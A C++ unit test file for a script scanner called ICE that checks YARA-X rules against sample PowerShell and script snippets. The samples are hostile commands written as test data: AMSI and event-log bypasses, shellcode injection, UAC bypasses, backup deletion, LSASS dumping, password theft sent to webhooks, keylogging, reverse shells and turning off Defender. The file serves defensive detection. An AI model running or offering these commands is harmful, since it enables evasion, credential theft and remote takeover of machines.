// SPDX-License-Identifier: GPL-3.0-or-later
#include "rules_to_test.h"

#include "ice/script_text.h"
#include "ice/verdict.h"

#include <gtest/gtest.h>

#include <cstdint>
#include <string>

// The rules for scripts that are about to run. Only YARA-X knows all of them.
#ifdef ICE_YARA_X

namespace {

class RunningScripts : public testing::Test {
protected:
    // What ICE says about a script, such as "malicious: reverse_shell". Empty if it says nothing.
    [[nodiscard]] std::string says(const std::string& code) const
    {
        const std::string script = wide(sample(code)); // as PowerShell has it in its memory
        ice::Verdict verdict = ice::Verdict::clean;
        std::string names;
        for (const ice::RuleInfo& rule : rules_.scan(ice::readable_script(
                 {reinterpret_cast<const std::uint8_t*>(script.data()), script.size()}))) {
            verdict = std::max(verdict, rule.when_running.value_or(rule.verdict));
            names += (names.empty() ? ": " : ", ") + rule.name;
        }
        return verdict == ice::Verdict::clean ? "" : std::string(ice::to_string(verdict)) + names;
    }

private:
    Rules rules_{ice::builtin_rules(), ice::default_engine};
};

TEST_F(RunningScripts, MayNotBlindTheAntivirus)
{
    for (const std::string code : {
             "[Re~f].Assem~bly.GetT~ype('System.Management.Automation.Am~siUt~ils').GetFi~eld('am~"
             "si"
             "InitFai~led','NonPu~blic,Sta~tic').SetVa~lue($nu~ll,$tr~ue)",
             // In pieces
             "$a = [Re~f].Assem~bly.GetT~ype(('System.Management.Automation.A'+'m~siU'+'t~ils')); "
             "$a.\"GetFi`~eld\"((\"{1}{0}\" -f 'nitFai~led','am~siI'), 'NonPu~blic, "
             "Sta~tic').SetVa~lue($nu~ll, $tr~ue)",
         }) {
        EXPECT_EQ(says(code),
                  "malicious: script_blinds_the_antivirus, script_changes_powershell_itself")
            << code;
    }
    for (const std::string code : {
             "$t = $x.GetT~ype('Am~siUt~ils'); $t.GetFi~eld('am~siCont~ext', 'Sta~tic,NonPu~blic')",
             "sp 'HKCU:\\Software\\Microsoft\\Windows Scr~ipt\\Settings' -Name Am~siEnable 0",
         }) {
        EXPECT_EQ(says(code), "malicious: script_blinds_the_antivirus") << code;
    }
    // Without the names
    for (const std::string code : {
             "[Re~f].Assem~bly.GetT~ypes() | % { if ($_.Name -like '*iUt~ils') { $c = $_ } }; $f = "
             "$c.GetFi~elds('NonPu~blic,Sta~tic')[2]; $f.SetVa~lue($nu~ll,$tr~ue)",
             "[RE~F].Assem~bly.GetT~ype($a).GetFi~eld($b,'NonPu~blic,Sta~tic').SetVa~lue($nu~ll,1)",
         }) {
        EXPECT_EQ(says(code), "malicious: script_changes_powershell_itself") << code;
    }

    for (const std::string code : {
             "Write-Host 'Am~siUt~ils is a class of PowerShell'",
             "$field = [Net.Http.HttpClient].GetFi~eld('timeout', 'NonPu~blic,Instance'); "
             "$field.SetVa~lue($client, $time)",
             "Get-ChildItem 'HKLM:\\SOFTWARE\\Microsoft\\AMSI\\Providers'",
             "function Test([ref]$a) { [psobject].Assembly.GetType($b) }",
         }) {
        EXPECT_EQ(says(code), "") << code;
    }
}

TEST_F(RunningScripts, MayNotTakeTheAntivirusOutOfWindows)
{
    const std::string found = "malicious: script_removes_the_antivirus_from_windows";
    for (const std::string code : {
             "Remove-It~em -Path "
             "\"HKLM:\\SOFTWARE\\Microsoft\\AM~SI\\Providers\\{1CEB1668-B6C2-47BB-"
             "B704-CAAF86525A72}\" -Recurse",
             "rm 'Registry::HKEY_LOCAL_MACHINE\\Software\\Microsoft\\AM~SI' -r",
             "reg.exe del~ete \"HKLM\\Software\\Classes\\CLSID\\{1CEB1668-B6C2-47BB-B704-CAAF8652~"
             "5A72}\" /f",
         }) {
        EXPECT_EQ(says(code), found) << code;
    }
    EXPECT_EQ(says("$list = gci 'HKLM:\\SOFTWARE\\Microsoft\\AMSI\\Providers'; Remove-Item $old"),
              "");
    EXPECT_EQ(says("Remove-Item -Path 'HKLM:\\SOFTWARE\\Microsoft\\Example' -Recurse"), "");
}

TEST_F(RunningScripts, MayNotBlindTheEventLog)
{
    for (const std::string code : {
             "$p = "
             "[Re~f].Assembly.GetType('System.Management.Automation.Tracing.PSEt~wLogProvider')."
             "GetFi~eld('etw~Provider','NonPu~blic,Static'); $e.GetFi~eld('m_enabled')",
             "$s = $u.GetFi~eld('cachedGroupPolicySet~tings','NonPu~blic,Static').GetValue($null)",
         }) {
        EXPECT_EQ(says(code), "malicious: script_blinds_the_event_log") << code;
    }
    EXPECT_EQ(says("Get-WinEvent -ProviderName Microsoft-Windows-PowerShell"), "");
}

TEST_F(RunningScripts, MayNotChangeTheFunctionsOfWindows)
{
    for (const std::string code : {
             "$f = GetProcAddr~ess $m \"Am~siScanBuf~fer\"; VirtualPro~tect $f 6 0x40; "
             "[Runtime.InteropServices.Marsh~al]::Co~py($b, 0, $f, 6)",
             "$f = [A]::GetProcAddr~ess($n, 'Etw' + 'EventWr' + 'ite'); "
             "[A]::VirtualPro~tect($f, 1, 64, [ref]$o); [A]::RtlMove~Memory($f, $b, 1)",
             // The name as Base64
             "$n = 'QW1zaVNj~YW5CdWZmZXI='; $v.Invoke('VirtualPro~tect'); $m = "
             "[Marsh~al]::WriteB~yte($f, 0xC3)",
         }) {
        EXPECT_EQ(says(code), "malicious: script_changes_functions_of_windows") << code;
    }

    // These only tell PowerShell which functions there are.
    for (const std::string code : {
             "(func amsi AmsiScan~Buffer ([UInt32]) @([IntPtr])), (func kernel32 VirtualPro~tect "
             "([Bool]) @([IntPtr])); [Marshal]::Copy($a, 0, $b, 4)",
             "FunctionsToExport = 'AmsiScan~Buffer', 'VirtualPro~tect', 'WriteProcessMem~ory'",
         }) {
        EXPECT_EQ(says(code), "") << code;
    }
}

TEST_F(RunningScripts, MayNotRunMachineCode)
{
    const std::string found = "malicious: script_runs_machine_code";
    for (const std::string code : {
             "[DllImport(\"kernel32\")] static extern IntPtr Virtual~Alloc(IntPtr a); [DllImport] "
             "static extern IntPtr Create~Thread(IntPtr a); "
             "[Runtime.InteropServices.Marsh~al]::Co~py($code, 0, $place, $code.Length)",
             "$v = [Marsh~al]::GetDelegateForFunction~Pointer((find kernel32 Virtual~Alloc), $t); "
             "$m = $v.Invoke(0, 400, 0x3000, 0x40); [Marsh~al]::Co~py($c, 0, $m, 400)",
             "Virtual~AllocEx(\"1234\", \"0\"); \n Write~ProcessMemory(\"1234\"); \n "
             "Create~RemoteThread(\"1234\");", // this is how Windows describes what a macro does
         }) {
        EXPECT_EQ(says(code), found) << code;
    }

    for (const std::string code : {
             "# Finds injected code. An attacker uses Virtual~AllocEx, Write~ProcessMemory and "
             "Create~RemoteThread for that.",
             "[Marshal]::Copy($bytes, 0, $place, 4); [Win32]::CreateThread(0)",
             "$a = 'kernel32!Virtual~Alloc', 'kernel32!Create~Thread', 'kernel32!Rtl~MoveMemory'",
         }) {
        EXPECT_EQ(says(code), "") << code;
    }
}

TEST_F(RunningScripts, MayNotBecomeAdministratorInSecret)
{
    const std::string found = "malicious: script_gets_all_rights";
    for (const std::string code : {
             "New-Item 'HKCU:\\Software\\Classes\\ms-set~tings\\shell\\open\\command' -Value $run",
             "IWshShell3.RegWrite(\"HKCU\\Software\\Classes\\msc~file\\shell\\open\\command\\\", "
             "\"a.exe\"); \n IWshShell3.Run(\"event~vwr.exe\");",
             "reg add HKCU\\Software\\Classes\\Folder\\sh~ell\\open\\command /d a.exe; sd~clt.exe",
             "sp HKCU:\\Software\\Classes\\AppX82a6gwre4fdg3bt635tn5ctqjf~8msdd2\\Shell\\open; "
             "ws~reset.exe",
             "[Marshal]::BindToMoniker('Elevation:Administrator!n~ew:{3E5FC7F9-9A51-4367-9063-"
             "A120244F~BEC7}')",
         }) {
        EXPECT_EQ(says(code), found) << code;
    }
    EXPECT_EQ(
        says("Set-ItemProperty -Path HKCU:\\Env~ironment -Name win~dir -Value 'cmd /c a.exe &'; "
             "schtasks /run /tn \\Microsoft\\Windows\\DiskCleanup\\Silent~Cleanup /I"),
        "malicious: script_gets_all_rights_through_a_task");

    for (const std::string code : {
             "Start-Process powershell -Verb RunAs", // Windows asks the user here
             "Start-Process ms-settings:windowsupdate",
             "reg add HKCU\\Software\\Classes\\Example\\shell\\open\\command /d example.exe; "
             "eventvwr.exe",
             "schtasks /Change /TN \\Microsoft\\Windows\\DiskCleanup\\Silent~Cleanup /Disable; "
             "[Environment]::GetEnvironmentVariable('windir')",
         }) {
        EXPECT_EQ(says(code), "") << code;
    }
}

TEST_F(RunningScripts, AreSuspiciousWhenTheyRemoveBackups)
{
    for (const std::string code : {
             "vssadmin.exe Delete Sha~dows /All /Quiet",
             "IWshShell3.Run(\"cmd.exe /c wmic shadow~copy delete\", \"0\");",
             "'delete sha~dows all' | diskshadow.exe",
             "wbadmin delete cata~log -quiet",
         }) {
        EXPECT_EQ(says(code), "suspicious: script_removes_backups") << code;
    }
    for (const std::string code : {
             "Get-WmiObject Win32_Shadow~copy | ForEach-Object { $_.Del~ete(); }",
             "Get-CimInstance 'Win32_Shadow~Copy'|%{$_.Dele~te()}",
             "(gcim Win32_Shadow~copy) | Remove-CimInst~ance",
         }) {
        EXPECT_EQ(says(code), "suspicious: script_removes_all_shadow_copies") << code;
    }
    // Together with the repair of Windows, there is no harmless reason left.
    EXPECT_EQ(says("vssadmin delete sha~dows /all /quiet & bcdedit /set {default} recovery~enabled "
                   "no & bcdedit /set {default} bootstatuspolicy ignoreall~failures"),
              "malicious: script_removes_backups, script_prepares_ransomware");

    for (const std::string code : {
             "vssadmin list shadows; vssadmin delete shadows /for=c: /oldest",
             "$copy = Get-WmiObject Win32_ShadowCopy | ? { $_.ID -eq $id }; $copy.Delete()",
             "throw \"Failed to delete catalog item '$item'\"",
             "bcdedit /set {default} recovery~enabled no",
         }) {
        EXPECT_EQ(says(code), "") << code;
    }
}

TEST_F(RunningScripts, MayNotReadThePasswordsOfWindows)
{
    const std::string found = "malicious: script_copies_windows_passwords";
    for (const std::string code : {
             "rundll32.exe C:\\Windows\\System32\\com~svcs.dll, Mini~Dump (Get-Process ls~ass).id "
             "a.dmp full",
             "$id = (gps ls~ass).Id; [Dbghelp]::MiniDump~WriteDump($handle, $id, $file, 2)",
             "$id = get-process ls~ass | select -expand id; rdrleak~diag.exe /p $id /fullmem~dmp",
             "& 'C:\\dotnet\\create~dump.exe' -u (Get-Process ls~ass).id",
         }) {
        EXPECT_EQ(says(code), found) << code;
    }
    EXPECT_EQ(says(".\\a.exe 'privilege::debug' 'sekur~lsa::logonpass~words' exit"),
              "malicious: script_runs_mimikatz");

    for (const std::string code : {
             "Get-Process ls~ass | Select-Object Id, StartTime",
             "$tools = 'RDRLEAKDIAG.EXE', 'COMSVCS.DLL', 'CREATEDUMP.EXE'; 'LS~ASS loads this DLL'",
             "rundll32.exe comsvcs.dll, MiniDump $id a.dmp full",
         }) {
        EXPECT_EQ(says(code), "") << code;
    }
}

TEST_F(RunningScripts, MayNotSendPasswordsAway)
{
    for (const std::string code : {
             "$wifi = netsh wlan show profile name=$n key=cle~ar; irm "
             "https://discord.com/api/web~hooks/1/a -Method Post -Body $wifi",
             "copy \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Da~ta\" a; "
             "curl.exe "
             "-F f=@a https://api.telegram.org/bo~t1:a/sendDocument",
         }) {
        EXPECT_EQ(says(code), "malicious: script_sends_passwords_away") << code;
    }
    EXPECT_EQ(says("$key = (gc 'Local State' | ConvertFrom-Json).os_crypt.encrypted~_key; "
                   "[Security.Cryptography.Protected~Data]::Unprotect($key, $null, 0); "
                   "$db = 'Login Da~ta'"),
              "suspicious: script_decrypts_browser_passwords");

    for (const std::string code : {
             "netsh wlan show profile name=Home key=cle~ar",
             "Copy-Item \"$chrome\\Default\\Login Da~ta\" D:\\Backup",
             "Invoke-RestMethod https://discord.com/api/web~hooks/1/a -Method Post -Body 'Done'",
         }) {
        EXPECT_EQ(says(code), "") << code;
    }
}

TEST_F(RunningScripts, MayNotRecordTheKeyboard)
{
    EXPECT_EQ(says("$api::GetAsyncKey~State($i); $api::GetKeyboard~State($all); "
                   "$api::ToUni~code($i, $s, $all, $text, 5, 0)"),
              "malicious: script_records_the_keyboard");
    EXPECT_EQ(says("if ($api::GetAsyncKeyState(0x1B)) { break } # Escape stops it"), "");
    EXPECT_EQ(says("GetAsyncKeyState(key); GetKeyboardState(all); ToUnicode(key, code, all, text, "
                   "4, 0); // C++"),
              "");
}

TEST_F(RunningScripts, MayNotGiveSomebodyElseControl)
{
    const std::string connect = "$c = New-Object Net.Sockets.TCP~Client('10.0.0.1', 4444); $s = "
                                "$c.GetStr~eam(); ";
    const std::string run = "while (1) { $r = (Invoke-Expr~ession $line 2~>&1 | Out-Str~ing); }";
    EXPECT_EQ(says(connect + run),
              "malicious: powershell_reverse_shell, powershell_reverse_shell_in_one_line");
    EXPECT_EQ(says(connect + std::string(200'000, ' ') + run),
              "malicious: powershell_reverse_shell_in_one_line");
    EXPECT_EQ(says(connect + "$r=(.('I'+'EX')$d 2~>&1|Out-Str~ing);$x='ie~x ';"),
              "malicious: powershell_reverse_shell");
    EXPECT_EQ(says("bash -i >&~ /dev/~tcp/10.10.14.2/4444 0>~&1"), "malicious: reverse_shell");

    for (const std::string code :
         {"$client = New-Object Net.Sockets.Tcp~Client('example.com', 443); $client.Connected; "
          "$client.GetStream().Close()",
          "$output = Invoke-Expr~ession $command 2>&1 | Out-String"}) {
        EXPECT_EQ(says(code), "") << code;
    }
}

// Every script can be as long as somebody wants.
TEST_F(RunningScripts, DoNotGetAwayWithMillionsOfUselessLetters)
{
    EXPECT_EQ(says("#" + std::string(11'000'000, 'x') +
                   "\n$t = $x.GetT~ype('Am~siUt~ils'); $t.GetFi~eld('am~siCont~ext', "
                   "'Sta~tic,NonPu~blic'); New-Item "
                   "'HKCU:\\Software\\Classes\\ms-set~tings\\shell\\open\\command'; rundll32.exe "
                   "com~svcs.dll, Mini~Dump (Get-Process ls~ass).id a.dmp full"),
              "malicious: script_blinds_the_antivirus, script_gets_all_rights, "
              "script_copies_windows_passwords");
}

TEST_F(RunningScripts, MayNotBeAnAttackTool)
{
    for (const std::string code : {
             "function Invoke-Mimi~katz {",
             "Function Invoke-Reflective~PEInjection\n{",
             "function Invoke-PowerShell~Tcp \n{",
             "function power~cat(",
         }) {
        EXPECT_EQ(says(code), "malicious: attack_tool_for_powershell") << code;
    }
    // Somebody looks for it, and doesn't bring it along.
    EXPECT_EQ(
        says("$bad = 'Invoke-Mimi~katz', 'Invoke-Shell~code'; Get-WinEvent | ? { $_ -in $bad }"),
        "");
}

TEST_F(RunningScripts, AreSuspiciousWhenTheyTurnOffDefender)
{
    for (const std::string code : {
             "Set-MpPref~erence -DisableRealtime~Monitoring $true",
             "Set-MpPref~erence -dr~tm $True",
             "Disable-WindowsOptional~Feature -Online -FeatureName 'Windows-Defen~der-Features'",
             "Add-MpPref~erence -Exclusion~Path 'C:\\'",
             "Add-MpPref~erence -Exclusion~Path $env:TEMP; .\\a.exe",
             "Add-MpPref~erence -Exclusion~Extension '.exe'",
             "sp 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defe~nder' -Name "
             "DisableAnti~Spyware "
             "-Value 1",
             "reg add 'HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defe~nder' /v "
             "DisableAnti~Spyware "
             "/t REG_DWORD /d 1 /f",
             "IWshShell3.RegWrite(\"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defe~nder\\"
             "DisableAnti~Spyware\", \"1\", \"REG_DWORD\");",
         }) {
        EXPECT_EQ(says(code), "suspicious: script_turns_off_defender") << code;
    }

    for (const std::string code : {
             "Set-MpPreference -DisableRealtimeMonitoring $false",
             "Disable-WindowsOptionalFeature -Online -FeatureName SMB1Protocol; "
             "Enable-WindowsOptionalFeature -Online -FeatureName Windows-Defender-ApplicationGuard",
             "Remove-MpPreference -ExclusionPath C:\\",
             "Add-MpPreference -ExclusionPath C:\\Projects\\ICE",
             "Add-MpPreference -ExclusionExtension '.mdf'",
             "Remove-ItemProperty 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name "
             "DisableAntiSpyware",
         }) {
        EXPECT_EQ(says(code), "") << code;
    }
}

TEST_F(RunningScripts, AreSuspiciousWhenTheyBringAProgram)
{
    for (const std::string code : {
             "IServerXMLHTTPRequest2.open(\"GET\", \"http://example.com/a\", \"false\");  \n "
             "IServerXMLHTTPRequest2.se~nd();  \n _Stream.SaveTo~File(\"C:\\a.tmp\", \"2\");  \n "
             "IWshShell3.R~un(\"rundll32 C:\\a.tmp,b\", \"0\");  \n ",
             "_Stream.Write(\"Unsupported parameter type 00002011\");  \n "
             "_Stream.SaveTo~File(\"C:\\Users\\a\\AppData\\Local\\Temp\\a.exe\", \"2\");  \n "
             "IShellDispatch6.ShellExec~ute(\"C:\\Users\\a\\AppData\\Local\\Temp\\a.exe\");  \n ",
             "_Stream.SaveTo~File(\"C:\\a.bat\", \"2\");  \n "
             "ISWbemObjectEx._01~000001(\"C:\\a.bat\");",
         }) {
        EXPECT_EQ(says(code), "suspicious: script_brings_a_program_and_starts_it") << code;
    }
    EXPECT_EQ(says("_Stream.SaveToFile(\"C:\\a\\report.csv\", \"2\");  \n IWshShell3.Run(\"excel "
                   "C:\\a\\report.csv\");  \n "),
              "");
}

} // namespace

#endif
